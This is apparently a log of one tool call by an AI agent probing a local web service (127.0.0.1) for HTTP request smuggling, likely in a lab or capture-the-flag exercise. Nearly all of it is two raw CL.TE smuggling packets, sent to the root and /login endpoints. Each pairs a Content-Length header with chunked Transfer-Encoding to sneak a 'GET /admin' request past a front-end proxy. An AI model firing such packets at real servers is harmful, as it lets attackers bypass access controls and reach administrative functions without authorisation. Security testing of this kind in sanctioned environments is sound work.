# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"cl_te_legal_chunk_retest","next_movements":[],"server_name":"","tool_compose_payload":"[{\"call_id\": \"cl_te_legal_chunk_root\", \"tool_name\": \"send_http_request_packet\", \"call_intent\": \"对/端点发送合法chunk(十六进制长度前缀包裹GET /admin)CL.TE包(CL:30覆盖完整chunked体，GET /admin走私前缀在CL外)观察错位\", \"depends_on\": [], \"params\": {\"packet\": \"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\nContent-Length: 30\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n15\\r\\nGET /admin HTTP/1.1\\r\\n0\\r\\n\\r\\nGET /admin HTTP/1.1\\r\\n\\r\\n\", \"https\": \"no\", \"redirect-times\": 0, \"timeout-seconds\": 10, \"regexp-match\": \"^(HTTP/|Server|Content-|Connection|Transfer|admin)\", \"context-line\": 20}}, {\"call_id\": \"cl_te_legal_chunk_login\", \"tool_name\": \"send_http_request_packet\", \"call_intent\": \"对/login端点发送合法chunk CL.TE包观察错位\", \"depends_on\": [], \"params\": {\"packet\": \"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\nContent-Length: 30\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n15\\r\\nGET /admin HTTP/1.1\\r\\n0\\r\\n\\r\\nGET /admin HTTP/1.1\\r\\n\\r\\n\", \"https\": \"no\", \"redirect-times\": 0, \"timeout-seconds\": 10, \"regexp-match\": \"^(HTTP/|Server|Content-|Connection|Transfer|admin)\", \"context-line\": 20}}]"}
```

